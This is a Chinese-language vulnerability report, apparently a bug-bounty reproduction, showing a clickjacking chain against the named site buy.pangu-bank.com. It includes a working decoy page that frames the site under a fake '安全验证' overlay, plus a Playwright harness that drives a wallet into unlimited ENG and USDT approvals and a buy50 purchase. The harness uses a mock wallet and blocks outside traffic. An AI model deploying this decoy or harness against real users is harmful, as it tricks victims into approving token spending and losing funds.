# buy.pangu-bank.com 跨站 iframe 点击劫持 → 驱动受害者钱包无限额授权 + buy50 支出

## 适用面 / 判据
目标购卡/钱包 SPA（本例 `https://buy.pangu-bank.com/#/card-activity`）**不返回 X-Frame-Options，也不返回 CSP frame-ancestors**，且站点用 EIP-1193 钱包连接 + personal_sign 登录 + ERC20 approve + 合约购卡。
=> 任意可控 origin 的父页可 iframe 嵌入购卡页，用"真实鼠标事件"（isTrusted=true）跨帧点击，把受害者钱包依次驱动到：
eth_requestAccounts → personal_sign(登录挑战) → approve(ENG, 2^256-1) → approve(USDT, 2^256-1) → buy50(300e18)。
最后一关只剩钱包自身确认弹窗（社会工程），因此是完整资金支出原语（high），不是"仅能嵌入"的中危。

## 前置条件
1. 目标无 XFO / CSP frame-ancestors（Step 0 一个 curl 30 秒定性）。
2. 受害者浏览器装了 EIP-1193 钱包（MetaMask 等），持有目标代币与少量原生币 gas。
3. 验证者只需任意可控 origin 的父页（真实场景为攻击者站点；实验室用 http://127.0.0.1:PORT，**不要 file://**，其 origin 为 opaque，会改变 ancestorOrigins 与部分浏览器行为）。
4. 本复现用**本地 mock EIP-1193 provider**（零真钱包、零私钥、零链上 RPC）；路由层只放行 buy.pangu-bank.com 与 127.0.0.1，其余 abort；登录端点 route.fulfill 本地合成，仅用于越过登录门（不影响 to/spender/金额）。

## Step 0：打点（1 个请求定性）
```bash
curl -sS -D - -o /dev/null --noproxy '*' -A "$ARTEX_UA" 'https://buy.pangu-bank.com/'
```
判据：200 且响应头里**没有** `x-frame-options`、**没有** `content-security-policy`（尤其没有 `frame-ancestors`）。
本目标实测（2026-11-10 19:47Z，HTTP/2）：
```
date: Tue, 10 Nov 2026 19:47:20 GMT
content-type: text/html
server: cloudflare
last-modified: Thu, 06 Aug 2026 00:46:44 GMT
nel: {"report_to":"cf-nel","success_fraction":0.0,"max_age":604800}
vary: Accept-Encoding
report-to: {"group":"cf-nel","max_age":604800,"endpoints":[{"url":"https://a.nel.cloudflare.com/report/v4?s=..."}]}
cf-cache-status: DYNAMIC
cf-ray: a5879184fc6dfe94-AMS
alt-svc: h3=":443"; ma=86400
```
（`/#/card-activity` 是 hash 路由，响应头相同；两个路径都打，排除单路径疏漏。）

## Step 1：具名 origin 父页（真正的点击劫持宿主）
关键点：`<iframe>` 覆盖整个视口，上面盖一层 `pointer-events:none` 的诱饵文本 —— 所有点击都落到 iframe 里，子帧看到的是可信输入事件。
```html
<!doctype html>
<html lang="zh-CN">
<head>
<meta charset="utf-8">
<title>安全验证 - 本地验证者父页 (127.0.0.1)</title>
<style>
  html,body{margin:0;padding:0;background:#f4f6fb;font-family:system-ui,"Segoe UI",Arial,sans-serif}
  #wrap{position:relative;width:1100px;height:900px;margin:0 auto}
  #f{position:absolute;left:0;top:0;width:1100px;height:900px;border:0}
  /* classic clickjacking decoy: visible text, no pointer events -> all clicks fall through to the iframe */
  #decoy{position:absolute;left:0;top:0;width:1100px;height:900px;pointer-events:none;
         background:linear-gradient(180deg,rgba(255,255,255,.82),rgba(255,255,255,.55));}
  #decoy h1{font-size:22px;margin:24px 32px 8px;color:#1b2a4a}
  #decoy p{font-size:14px;margin:4px 32px;color:#40506e}
</style>
</head>
<body>
<div id="wrap">
  <iframe id="f" src="https://buy.pangu-bank.com/#/card-activity" referrerpolicy="no-referrer"></iframe>
  <div id="decoy">
    <h1>安全验证</h1>
    <p>请点击页面任意位置以继续验证（本地验证者父页，具名 origin http://127.0.0.1:18089，非 file://）。</p>
  </div>
</div>
</body>
</html>
```
起服务：`python3 -m http.server 18089 --bind 127.0.0.1`（下方 harness 自带 ThreadingHTTPServer）。

## Step 2：驱动 harness（Playwright + 本地 mock provider，完整脚本）
```python
#!/usr/bin/env python3
# independent re-verification of the clickjacking -> wallet fund-outflow chain
# from a NAMED-ORIGIN parent page served over http://127.0.0.1:18089 (NOT file://).
#
# Chain: connect -> login -> basic card -> 50/50 payment -> exchange -> approve ENG -> approve USDT
#        -> exchange again -> buy50(uint256 300e18) to cardEnergyContractV2.
# Every click is a real (trusted) mouse event dispatched by Chrome's input pipeline at top-level
# coordinates over the iframe; nothing is dispatched into the child document by JS.
#
# Safety/scope:
#  - parent page + all assets served from 127.0.0.1 only;
#  - window.ethereum is a LOCAL mock EIP-1193 provider (no real wallet, no keys, no chain RPC);
#  - route layer aborts every request whose host is not buy.pangu-bank.com or 127.0.0.1;
#    upstream login endpoints are answered with local synthetic JSON (route.fulfill -> no packet
#    leaves the machine) purely to step over the login gate.
import asyncio, json, os, sys, threading, time, hashlib
from functools import partial
from http.server import ThreadingHTTPServer, SimpleHTTPRequestHandler
from urllib.parse import urlparse
from playwright.async_api import async_playwright

OUT = os.path.dirname(os.path.abspath(__file__))
PORT = int(os.environ.get("PORT", "18089"))
RUN_ID = os.environ.get("RUN_ID", "1")
BUY = "buy.pangu-bank.com"
PARENT = "http://127.0.0.1:%d/parent_127.html" % PORT

ACCT = "0x" + "ab" * 20                  # 哨兵地址，非真实账户
SIG = "0x" + "11" * 65                   # 哨兵签名，mock 用
CHALLENGE = "LOGIN_TOPANGU_ZZ29089"      # 合成登录挑战，仅用于越过登录门
TOKEN = "cj29089token"                   # 合成登录回执

ENG = "0x56b9fc0e5968a2a451fae3d46c1539834dd49938"
USDT = "0x55d398326f99059ff775485246999027b3197955"
ENERGYV2 = "0x0c60c91425cb855c4ae93939bf28ea37e6c1cb07"

INIT = r"""
(() => {
  const ACCT='%ACCT%', SIG='%SIG%';
  window.__WALLET_LOG=[]; window.__CLICKS=[]; window.__PHASE='boot'; window.__ERRS=[];
  window.__STATE={approved:{},txs:{},nonce:0,block:0x100};
  window.addEventListener('error',function(e){try{window.__ERRS.push({t:'error',msg:String(e.message||'').slice(0,300),phase:window.__PHASE})}catch(_){}});
  window.addEventListener('unhandledrejection',function(e){try{var r=e.reason;
    window.__ERRS.push({t:'rejection',msg:String((r&&r.message)||r).slice(0,400),phase:window.__PHASE})}catch(_){}});
  let seq=0, granted=false;
  const WORD=(n)=>n.toString(16).padStart(64,'0');
  const mkHash=()=>{const n=++window.__STATE.nonce; return '0x'+WORD(BigInt(n)).slice(0,60)+'abcd';};
  const brief=(v)=>{try{const s=JSON.stringify(v);return s.length>240?s.slice(0,240)+'...':s}catch(e){return String(v)}};
  const rec=(m,p,extra,res,err)=>{try{if(window.__WALLET_LOG.length<3000){
    let tis=null; try{tis=(window.top===window)}catch(e){tis='throw'}
    let anc=null; try{anc=Array.from(location.ancestorOrigins||[]).slice(0,4).join(',')}catch(e){}
    window.__WALLET_LOG.push({i:seq++,phase:window.__PHASE||null,method:String(m),origin:location.origin,
      ancestor_origins:anc,top_is_self:tis,
      params:(()=>{try{return JSON.parse(JSON.stringify(p===undefined?null:p))}catch(e){return String(p)}})(),
      res:brief(res), err:err?String(err).slice(0,300):null, extra:extra||null, ts:Date.now()})}}catch(e){}};
  document.addEventListener('click',e=>{try{window.__CLICKS.push({x:e.clientX,y:e.clientY,trusted:e.isTrusted,
    phase:window.__PHASE||null, tgt:(e.target.tagName+'.'+String(e.target.className).slice(0,50)),
    txt:(e.target.innerText||'').slice(0,30)})}catch(_){}},true);
  const ZERO='0x'+WORD(0n), MAXV='0x'+WORD((1n<<256n)-1n);
  const curBlock=()=>window.__STATE.block;
  const ethCall=(p)=>{const tx=(p&&p[0])||{};const to=String(tx.to||'').toLowerCase();const d=String(tx.data||tx.input||'');
    const sel=d.slice(0,10).toLowerCase();
    if(sel==='0x70a08231')return '0x'+WORD(10n**30n);               // balanceOf
    if(sel==='0xdd62ed3e'){                                          // allowance(owner,spender)
      const sp='0x'+d.slice(98,138).toLowerCase();                    // arg2 tail = spender address
      return window.__STATE.approved[to+':'+sp]?MAXV:ZERO;}
    if(sel==='0x313ce567')return '0x'+WORD(18n);                     // decimals
    return ZERO};
  const blk=(num)=>{const n=(num&&/^0x[0-9a-f]+$/i.test(String(num)))?parseInt(String(num),16):curBlock();
    return {number:'0x'+n.toString(16),hash:'0x'+'22'.repeat(32),parentHash:'0x'+'33'.repeat(32),
    nonce:'0x0000000000000000',sha3Uncles:'0x'+'44'.repeat(32),logsBloom:'0x'+'00'.repeat(256),
    transactionsRoot:'0x'+'55'.repeat(32),stateRoot:'0x'+'66'.repeat(32),receiptsRoot:'0x'+'77'.repeat(32),
    miner:ACCT,difficulty:'0x0',totalDifficulty:'0x0',extraData:'0x',size:'0x0',gasLimit:'0x1c9c380',
    gasUsed:'0x0',timestamp:'0x60000000',baseFeePerGas:'0x3b9aca00',transactions:[],uncles:[]}};
  const receipt=(h)=>{const key=String(h||'').toLowerCase();const tx=window.__STATE.txs[key];
    if(!tx)return null;
    const bn=tx.blk!=null?tx.blk:curBlock();
    return {transactionHash:h,transactionIndex:'0x0',blockHash:'0x'+'22'.repeat(32),
      blockNumber:'0x'+bn.toString(16),
      from:ACCT,to:tx.to||null,cumulativeGasUsed:'0x30000',gasUsed:'0x30000',contractAddress:null,
      logs:[],logsBloom:'0x'+'00'.repeat(256),status:'0x1',effectiveGasPrice:'0x3b9aca00',type:'0x2'}};
  const txbyhash=(h)=>{const key=String(h||'').toLowerCase();const tx=window.__STATE.txs[key];
    if(!tx)return null;
    const bn=tx.blk!=null?tx.blk:curBlock();
    return {hash:h,blockHash:'0x'+'22'.repeat(32),blockNumber:'0x'+bn.toString(16),transactionIndex:'0x0',
      from:ACCT,to:tx.to||null,value:tx.value||'0x0',nonce:'0x0',gas:'0x30000',
      gasPrice:'0x3b9aca00',maxFeePerGas:'0x3b9aca00',maxPriorityFeePerGas:'0x3b9aca00',
      input:tx.data||'0x',type:'0x2',chainId:'0x38',accessList:[],
      v:'0x0',r:'0x'+'01'.repeat(32),s:'0x'+'02'.repeat(32),yParity:'0x0'}};
  const eth={isMetaMask:true,get selectedAddress(){return granted?ACCT:null},chainId:'0x38',networkVersion:'56',
    request:function(args){
      const m=(args&&args.method)||'',p=(args&&args.params)||null;let out=null;
      try{switch(m){
        case 'eth_requestAccounts': granted=true; out=[ACCT];
          try{ (eth._h||[]).forEach(h=>{try{h({method:'accountsChanged',params:[ACCT]})}catch(e){}}); }catch(e){} break;
        case 'eth_accounts': out=granted?[ACCT]:[]; break;
        case 'eth_chainId': out='0x38'; break;
        case 'net_version': out='56'; break;
        case 'eth_blockNumber': { window.__STATE.block+=1; out='0x'+window.__STATE.block.toString(16); break; }
        case 'eth_getBlockByNumber': out=blk(p&&p[0]); break;
        case 'eth_getBlockByHash': out=blk(null); break;
        case 'eth_call': out=ethCall(p); break;
        case 'eth_estimateGas': out='0x30000'; break;
        case 'eth_gasPrice': out='0x3b9aca00'; break;
        case 'eth_maxPriorityFeePerGas': out='0x3b9aca00'; break;
        case 'eth_feeHistory': out={oldestBlock:'0x100',baseFeePerGas:['0x3b9aca00','0x3b9aca00'],gasUsedRatio:[0.1],reward:[['0x3b9aca00']]}; break;
        case 'eth_getBalance': out='0x'+WORD(10n**30n); break;
        case 'eth_getTransactionCount': out='0x0'; break;
        case 'eth_getCode': out='0x'; break;
        case 'eth_sendTransaction': {
          try{const t=(p&&p[0])||{};const dd=String(t.data||t.input||'');const sl=dd.slice(0,10).toLowerCase();
            out=mkHash(); const key=out.toLowerCase();
            window.__STATE.txs[key]={to:t.to,from:t.from,value:t.value,data:dd,selector:sl,phase:window.__PHASE,blk:null};
            if(sl==='0x095ea7b3'){const tk=String(t.to||'').toLowerCase();const sp='0x'+dd.slice(34,74).toLowerCase();
              window.__STATE.approved[tk+':'+sp]=true;}
          } catch(e){out='0x'+'99'.repeat(32)} break;}
        case 'eth_getTransactionReceipt': out=receipt((p&&p[0])||''); break;
        case 'eth_getTransactionByHash': out=txbyhash((p&&p[0])||''); break;
        case 'personal_sign': case 'eth_sign': out=SIG; break;
        case 'wallet_switchEthereumChain': case 'wallet_addEthereumChain': out=null; break;
        case 'wallet_getPermissions': out=granted?[{parentCapability:'eth_accounts'}]:[]; break;
        case 'wallet_requestPermissions': granted=true; out=[{parentCapability:'eth_accounts'}]; break;
        default: out=null;}}
      catch(e){out=null;rec(m,p,null,out,String(e));return Promise.resolve(out)}
      const extra={};
      if(m==='personal_sign'||m==='eth_sign'){try{const raw=String((p&&p[0])||'');extra.message_raw=raw;
        if(/^0x[0-9a-fA-F]*$/.test(raw))extra.message_utf8=decodeURIComponent(raw.slice(2).replace(/../g,'%$&'));else extra.message_utf8=raw;}
        catch(e){extra.decode_error=String(e)}}
      rec(m,p,extra,out,null); return Promise.resolve(out);},
    enable:function(){return this.request({method:'eth_requestAccounts'})},
    send:function(m,p){return this.request({method:typeof m==='string'?m:(m&&m.method),params:typeof m==='string'?p:(m&&m.params)})},
    on:function(e,h){rec('on',e,null,null,null); if(e==='accountsChanged'){(eth._h=eth._h||[]).push(h);}},
    once:function(e,h){rec('once',e,null,null,null)},
    removeListener:function(e){rec('removeListener',e,null,null,null)},
    addListener:function(e,h){rec('addListener',e,null,null,null)},
    isConnected:function(){return true}};
  window.ethereum=eth;
  window.__APPROVED_DUMP=()=>JSON.stringify(window.__STATE.approved);
  if(!Array.isArray(window.ethereumProviders))window.ethereumProviders=[eth];
})();
""".replace("%ACCT%", ACCT).replace("%SIG%", SIG)

SEL = {"0x0dde10f6": "buy50(uint256)"}


def dec(e):
    try:
        tx = e["params"][0]; d = tx.get("data") or tx.get("input") or ""; sel = d[:10].lower(); a = d[10:74]
        out = {"phase": e.get("phase"), "to": tx.get("to"), "from": tx.get("from"),
               "value": tx.get("value"), "selector": sel, "fn": SEL.get(sel, "unknown"),
               "origin": e.get("origin"), "ancestor_origins": e.get("ancestor_origins"),
               "top_is_self": e.get("top_is_self"), "ts": e.get("ts")}
        if sel == "0x095ea7b3":
            out["fn"] = "approve(address,uint256)"
            out["spender"] = "0x" + d[34:74]
            out["amount_dec"] = int(d[74:138], 16) if len(d) >= 138 else None
        out["request_json"] = {"to": tx.get("to"), "from": tx.get("from"),
                               "value": tx.get("value"), "data": d}
        return out
    except Exception as ex:
        return {"error": repr(ex)}


class QuietHandler(SimpleHTTPRequestHandler):
    def log_message(self, fmt, *args):
        pass


async def run_once():
    res = {"intent": 29089, "run": RUN_ID, "parent_origin": PARENT,
           "account": ACCT, "steps": [], "timeline": []}
    async with async_playwright() as p:
        b = await p.chromium.launch(headless=True, executable_path="/usr/bin/google-chrome",
            args=["--no-sandbox", "--disable-dev-shm-usage", "--ignore-certificate-errors", "--no-proxy-server",
                  "--disable-blink-features=AutomationControlled", "--disable-quic",
                  "--host-resolver-rules=MAP buy.pangu-bank.com 104.21.1.233"])
        ctx = await b.new_context(viewport={"width": 1160, "height": 950}, ignore_https_errors=True)
        await ctx.add_init_script(INIT)
        st = {"blocked": [], "synth": [], "buy_reqs": []}

        async def handler(route):
            u = route.request.url
            try:
                host = urlparse(u).hostname
            except Exception:
                host = None
            if host == BUY:
                st["buy_reqs"].append({"m": route.request.method, "u": u})
                await route.continue_(); return
            if host in ("127.0.0.1", "localhost"):
                await route.continue_(); return
            if u.startswith(("data:", "blob:", "about:", "file:", "chrome:")):
                await route.continue_(); return
            path = urlparse(u).path
            # 登录门：合成回包（无真实外联），只为越过登录
            if host == "api.panguassert.com" and path.endswith("/Users/AddressAny"):
                st["synth"].append("AddressAny")
                await route.fulfill(status=200, content_type="application/json", body=json.dumps({"success": True, "code": "", "msg": "", "data": True})); return
            if host == "api.panguassert.com" and path.endswith("/Users/Info"):
                st["synth"].append("Info")
                await route.fulfill(status=200, content_type="application/json", body=json.dumps({"success": True, "code": "", "msg": "", "data": {}})); return
            if host == "api.panguassert.com" and path.endswith("/Users/GetKey"):
                st["synth"].append("GetKey")
                await route.fulfill(status=200, content_type="application/json", body=json.dumps({"success": True, "code": "", "msg": "", "data2": None, "data": CHALLENGE})); return
            if host == "api.panguassert.com" and path.endswith("/Users/UserLoginAddress"):
                st["synth"].append("UserLoginAddress")
                await route.fulfill(status=200, content_type="application/json", body=json.dumps({"success": True, "code": "", "msg": "", "data": TOKEN})); return
            st["blocked"].append(u)
            await route.abort()

        await ctx.route("**/*", handler)
        page = await ctx.new_page()
        logs = []
        page.on("console", lambda m: logs.append({"t": m.type, "x": m.text[:300]}))
        page.on("pageerror", lambda e: logs.append({"t": "pageerror", "x": str(e)[:500]}))
        await page.goto(PARENT, wait_until="load", timeout=45000)
        fr = None
        for _ in range(40):
            c = [f for f in page.frames if BUY in f.url]
            if c: fr = c[0]; break
            await page.wait_for_timeout(1000)
        await page.wait_for_timeout(8000)
        if not fr:
            res["error"] = "no frame"; await b.close()
            open(os.path.join(OUT, "run%s.json" % RUN_ID), "w").write(json.dumps(res, ensure_ascii=False, indent=1))
            print("NO FRAME"); return res
        off = await page.evaluate("()=>{const r=document.getElementById('f').getBoundingClientRect();return {x:r.x,y:r.y};}")
        res["cross_origin"] = await fr.evaluate(r"""()=>({url:location.href,origin:location.origin,
            top_is_self:(()=>{try{return window.top===window}catch(e){return 'throw'}})(),
            ancestor_origins:Array.from(location.ancestorOrigins||[]).join(','),
            provider:!!window.ethereum,
            userActivation:(()=>{try{const u=navigator.userActivation;return {isActive:u.isActive,hasBeenActive:u.hasBeenActive}}catch(e){return null}})()})""")
        res["parent_doc"] = {"origin": await page.evaluate("()=>location.origin"),
                             "href": await page.evaluate("()=>location.href")}

        async def set_phase(ph):
            res["timeline"].append({"t": "phase", "phase": ph, "ts": time.time()})
            try: await fr.evaluate("(p)=>{window.__PHASE=p}", ph)
            except Exception: pass

        async def w():
            try: return await fr.evaluate("()=>window.__WALLET_LOG||[]")
            except Exception: return []

        async def txt():
            try: return (await fr.evaluate("()=>document.body?document.body.innerText:''"))[:2000]
            except Exception: return ""

        async def msgs():
            try: return await fr.evaluate("()=>[...document.querySelectorAll('.n-message,.n-notification')].map(x=>(x.innerText||'').slice(0,120))")
            except Exception: return []

        async def ua():
            try: return await fr.evaluate("()=>{try{const u=navigator.userActivation;return {isActive:u.isActive,hasBeenActive:u.hasBeenActive}}catch(e){return null}}")
            except Exception: return None

        async def rect_js(js, arg=None):
            try:
                if arg is None:
                    return await fr.evaluate(js)
                return await fr.evaluate(js, arg)
            except Exception as e: return {"err": repr(e)[:150]}

        async def shot(name):
            try: await page.screenshot(path=os.path.join(OUT, name + ".png"))
            except Exception: pass

        def brief(wl, start):
            return [{"method": e.get("method"), "phase": e.get("phase"), "res": e.get("res"), "err": e.get("err"),
                     "tx": dec(e) if e.get("method") == "eth_sendTransaction" else None}
                    for e in wl[start:]]

        nclicks = {"n": 0}

        async def click_step(name, r, wait_ms=2500):
            step = {"name": name, "elem": r}
            if not r or "x" not in r:
                step["skipped"] = "not found"; res["steps"].append(step); return None
            inner = [r["x"] + r["w"] / 2.0, r["y"] + r["h"] / 2.0]
            px, py = off["x"] + inner[0], off["y"] + inner[1]
            step["at"] = [round(px, 1), round(py, 1)]
            step["hit_inside_frame"] = await fr.evaluate(
                "(p)=>{const e=document.elementFromPoint(p[0],p[1]);return e?(e.tagName+'.'+String(e.className).slice(0,60)+(e.innerText?('['+(e.innerText||'').trim().slice(0,20)+']'):'')):null}",
                inner)
            step["userActivation_before"] = await ua()
            before = len(await w())
            nclicks["n"] += 1
            step["click_index"] = nclicks["n"]
            await page.mouse.move(px, py); await page.wait_for_timeout(80)
            await page.mouse.click(px, py)
            await page.wait_for_timeout(wait_ms)
            step["userActivation_after"] = await ua()
            wl = await w()
            step["wallet_new"] = brief(wl, before)
            step["msgs"] = await msgs()
            step["text_tail"] = (await txt())[-500:]
            await shot("run%s_%s" % (RUN_ID, name))
            res["steps"].append(step)
            return step

        OVERLAY = r"""()=>({visible:!!document.querySelector('.approval-plugin-overlay'),
            rows:[...document.querySelectorAll('.approval-item')].map(li=>({txt:(li.innerText||'').replace(/\s+/g,' ').trim().slice(0,60),
                approved:li.classList.contains('approved'),approving:li.classList.contains('approving')})),
            approveBtns:[...document.querySelectorAll('button.approve-btn')].map(b=>(b.innerText||'').trim())})"""

        ROW_BTN = r"""(name)=>{const rows=[...document.querySelectorAll('.approval-item')];
            const li=rows.find(x=>(x.innerText||'').toUpperCase().includes(name));
            if(!li)return null; const b=li.querySelector('button.approve-btn');
            if(!b)return {noButton:true};const r=b.getBoundingClientRect();
            return {x:r.x,y:r.y,w:r.width,h:r.height,txt:(b.innerText||'').trim(),disabled:!!b.disabled};}"""

        EXCH = r"""()=>{const e=[...document.querySelectorAll('div.mbutton,button')].filter(x=>(x.innerText||'').trim()==='立即兑换')[0];
            if(!e)return null;const r=e.getBoundingClientRect();return {x:r.x,y:r.y,w:r.width,h:r.height,disabled:!!e.disabled};}"""

        # ---- NEGATIVE CONTROL: synthetic (untrusted) click dispatched by the parent on the iframe element ----
        await set_phase("CTRL_synthetic")
        ctrl_before = len(await w())
        await page.evaluate("""()=>{const f=document.getElementById('f');
            f.dispatchEvent(new MouseEvent('click',{bubbles:true,cancelable:true,clientX:550,clientY:599}));
            f.dispatchEvent(new MouseEvent('mousedown',{bubbles:true,cancelable:true,clientX:550,clientY:599}));
            f.dispatchEvent(new MouseEvent('mouseup',{bubbles:true,cancelable:true,clientX:550,clientY:599}));}""")
        await page.wait_for_timeout(2500)
        ctrl_after = await w()
        res["control_synthetic_click"] = {
            "wallet_calls_triggered": len(ctrl_after) - ctrl_before,
            "frame_click_log": await fr.evaluate("()=>window.__CLICKS||[]"),
            "note": "synthetic events on the <iframe> element do not cross into the child document; expect 0"}

        # ---- setup ----
        await set_phase("setup")
        r1 = await rect_js(r"""()=>{const e=[...document.querySelectorAll('div.mbutton,button')].filter(x=>(x.innerText||'').trim()==='连接钱包')[0];
            if(!e)return null;const r=e.getBoundingClientRect();return {x:r.x,y:r.y,w:r.width,h:r.height};}""")
        await click_step("01_connect", r1, 3500)
        await page.wait_for_timeout(3000)
        for attempt in range(3):
            r2r = await rect_js(r"""()=>{const e=[...document.querySelectorAll('div.mbutton,button')].filter(x=>(x.innerText||'').trim()==='登录')[0];
                if(!e)return null;const r=e.getBoundingClientRect();return {x:r.x,y:r.y,w:r.width,h:r.height};}""")
            await click_step("02_login_%d" % (attempt + 1), r2r, 5000)
            gate = await rect_js(r"""()=>!!document.querySelector('.Faucet-entrance-box')""")
            if gate is False: break
        r3 = await rect_js(r"""()=>{const e=[...document.querySelectorAll('button')].find(x=>(x.innerText||'').trim()==='基础卡');
            if(!e)return null;const r=e.getBoundingClientRect();return {x:r.x,y:r.y,w:r.width,h:r.height};}""")
        r4 = await rect_js(r"""()=>{const e=[...document.querySelectorAll('div,span')].find(x=>(x.innerText||'').trim()==='50% ENG + 50% USDT');
            if(!e)return null;const r=e.getBoundingClientRect();return {x:r.x,y:r.y,w:r.width,h:r.height};}""")
        await click_step("03_basic_card", r3, 900)
        await click_step("04_payment_50_50", r4, 900)

        # ---- exchange #1 with allowance = 0 -> approve modal ----
        await set_phase("B_exchange_allowance0")
        await click_step("05_exchange_first", await rect_js(EXCH), 5000)
        res["overlay_after_first_exchange"] = await rect_js(OVERLAY)
        res["clicks_after_modal_open"] = nclicks["n"]

        # ---- approve ENG ----
        await set_phase("C1_approve_ENG")
        await click_step("06_approve_ENG", await rect_js(ROW_BTN, "ENG"), 6000)
        res["overlay_after_eng_approve"] = await rect_js(OVERLAY)
        res["clicks_after_eng_approve"] = nclicks["n"]
        before = len(await w())
        await page.wait_for_timeout(3000)
        res["noclick_after_eng"] = brief(await w(), before)

        # ---- approve USDT ----
        await set_phase("C2_approve_USDT")
        btn = await rect_js(ROW_BTN, "USDT")
        res["usdt_btn"] = btn
        if btn and "x" in btn:
            await click_step("07_approve_USDT", btn, 6000)
            res["overlay_after_usdt_approve"] = await rect_js(OVERLAY)
            res["clicks_after_usdt_approve"] = nclicks["n"]
            before = len(await w())
            await page.wait_for_timeout(3000)
            res["noclick_after_usdt"] = brief(await w(), before)

        # ---- exchange #2 -> expect buy50 tx ----
        await set_phase("D_exchange_again_buy")
        ov = {"visible": True}
        for _i in range(10):
            ov = await rect_js(OVERLAY)
            if not ov.get("visible"): break
            await page.wait_for_timeout(1000)
        res["overlay_before_exchange2"] = ov
        await click_step("08_exchange_again", await rect_js(EXCH), 8000)
        res["overlay_final"] = await rect_js(OVERLAY)
        res["clicks_at_buy"] = nclicks["n"]
        res["page_text_after_buy"] = (await txt())[:1200]
        res["msgs_after_buy"] = await msgs()
        await shot("run%s_09_after_buy" % RUN_ID)

        wl = await w()
        res["all_send_tx"] = [dec(e) for e in wl if isinstance(e, dict) and e.get("method") == "eth_sendTransaction"]
        res["approve_txs"] = [d for d in res["all_send_tx"] if d.get("selector") == "0x095ea7b3"]
        res["buy_txs"] = [d for d in res["all_send_tx"] if d.get("selector") == "0x0dde10f6"]
        res["personal_sign"] = [{"phase": e.get("phase"), "extra": e.get("extra"), "origin": e.get("origin"),
                                 "ancestor_origins": e.get("ancestor_origins")}
                                for e in wl if isinstance(e, dict) and e.get("method") in ("personal_sign", "eth_sign")]
        res["trusted_clicks_in_frame"] = [c for c in (await fr.evaluate("()=>window.__CLICKS||[]")) if c.get("trusted")]
        res["clicks_in_frame_total"] = len(await fr.evaluate("()=>window.__CLICKS||[]"))
        res["wallet_methods"] = [e.get("method") for e in wl if isinstance(e, dict)]
        res["approved_dump"] = await fr.evaluate("()=>window.__APPROVED_DUMP&&window.__APPROVED_DUMP()")
        res["page_errors"] = await fr.evaluate("()=>window.__ERRS||[]")
        res["final_text"] = (await txt())[:1500]
        res["blocked_hosts"] = sorted(set(urlparse(u).hostname or u for u in st["blocked"]))
        res["synth_upstream"] = st["synth"]
        res["buy_request_urls"] = [x["u"] for x in st["buy_reqs"]]
        res["console"] = logs[-20:]
        await shot("run%s_99_final" % RUN_ID)
        await b.close()
    with open(os.path.join(OUT, "run%s.json" % RUN_ID), "w") as f:
        json.dump(res, f, ensure_ascii=False, indent=1)
    print("WROTE run%s.json" % RUN_ID)
    print(json.dumps({k: res.get(k) for k in ["cross_origin", "control_synthetic_click",
                                              "overlay_after_first_exchange", "overlay_after_eng_approve",
                                              "overlay_after_usdt_approve", "overlay_final",
                                              "clicks_at_buy", "buy_txs", "approve_txs",
                                              "page_errors", "blocked_hosts"]},
                     ensure_ascii=False, indent=1)[:6000])
    return res


if __name__ == "__main__":
    handler = partial(QuietHandler, directory=OUT)
    srv = ThreadingHTTPServer(("127.0.0.1", PORT), handler)
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    try:
        asyncio.run(run_once())
    finally:
        srv.shutdown()
```
跑法：
```bash
PORT=18089 RUN_ID=1 python3 clickjack_http_parent.py    # 依次跑 3 次验证稳定性
```
要点：
- 顶层坐标 = iframe 偏移 + 子帧元素中心；用 `page.mouse.move/click` 发真实事件（**不要**对 iframe 元素 dispatchEvent，合成事件不跨文档边界）。
- mock provider 记录每次 `request()` 的 method/入参/origin/ancestorOrigins；`eth_call` 的 `allowance` 初始返回 0，`approve` 后返回 MAX，从而把应用推到"首次授权"分支。
- 交易参数（to/value/data）由目标页面自己生成，mock 只回执、不参与构造 —— 这是排除"我们自己造交易"的关键。

## 观察到的序列（3/3 次一致）
| 动作 | 钱包调用 |
|---|---|
| 点「连接钱包」 | `eth_requestAccounts` → 已连接态 |
| 点「登录」 | `personal_sign` message=`0x4c4f47494e5f544f50414e47555f5a5a3239303839`（"LOGIN_TOPANGU_ZZ29089"），origin=`https://buy.pangu-bank.com`，ancestorOrigins=`http://127.0.0.1:18089` |
| 基础卡 / 50% ENG + 50% USDT / 立即兑换 | allowance=0 → 弹出授权层（ENG 授权、USDT 授权两行） |
| 「ENG 授权」 | `eth_sendTransaction` to=`0x56b9fc0e5968a2a451fae3d46c1539834dd49938`，data=`0x095ea7b3` + spender `0x0c60c91425cb855c4ae93939bf28ea37e6c1cb07` + `ffff…ffff`（2^256-1） |
| 「USDT 授权」 | to=`0x55d398326f99059ff775485246999027b3197955`，同 spender、同无限额 |
| 「立即兑换」（第二次） | `eth_sendTransaction` to=`0x0c60c91425cb855c4ae93939bf28ea37e6c1cb07`，data=`0x0dde10f6` + `0x…1043561a8829300000`（buy50(uint256)=300e18），value=`0x0` |

总共 8 次真实鼠标点击（帧内 9 条 isTrusted=true click，含一次布局点击），完成 6 个必需动作。

## 交叉校验（排除伪造/前端写死错误）
页面自身加载 `https://buy.pangu-bank.com/contract_56.json?v=2026-08-06_164553`（sha256 `f67b36e5eeb086e6d241001ade1ef79cb1d3af219a7421dfcf7978774716f90f`）：
```json
{
    "contracts": {
        "cardBuyContract": {
            "address": "0x4C040eC7388B0484303aB5F7f1607A146b39D3ab",
            "name": "卡片购买合约",
            "type": "contract"
        },
        "cardEnergyContractV2": {
            "address": "0x0C60c91425cb855c4Ae93939bF28EA37E6C1cb07",
            "name": "能量值兑换银行卡合约V2",
            "type": "contract"
        }
    },
    "tokens": [
        {"address": "0x55d398326f99059fF775485246999027B3197955", "name": "USDT", "symbol": "USDT", "decimals": 18},
        {"address": "0x56B9fC0E5968A2a451faE3d46c1539834Dd49938", "name": "ENG", "symbol": "ENG", "decimals": 18}
    ]
}
```
to / spender / 代币地址与之逐项一致。

## 阴性对照（必须做）
父页对 `<iframe>` 元素 `dispatchEvent(new MouseEvent('click'/'mousedown'/'mouseup'))`：
- `wallet_calls_triggered = 0`
- 子帧 `__CLICKS = []`
说明合成事件不跨文档边界；后续所有效果只能来自真实（可信）输入事件，避免把"JS 直接调 provider"误判成点击劫持。

## 失败时的常见原因
1. **file:// 打开父页**：opaque origin，`ancestorOrigins` 为空，部分环境行为不同；一律用 `http://127.0.0.1:PORT` 或真实域名。
2. **用 dispatchEvent 打 iframe**：永远不会跨进子文档，必然 0 调用。
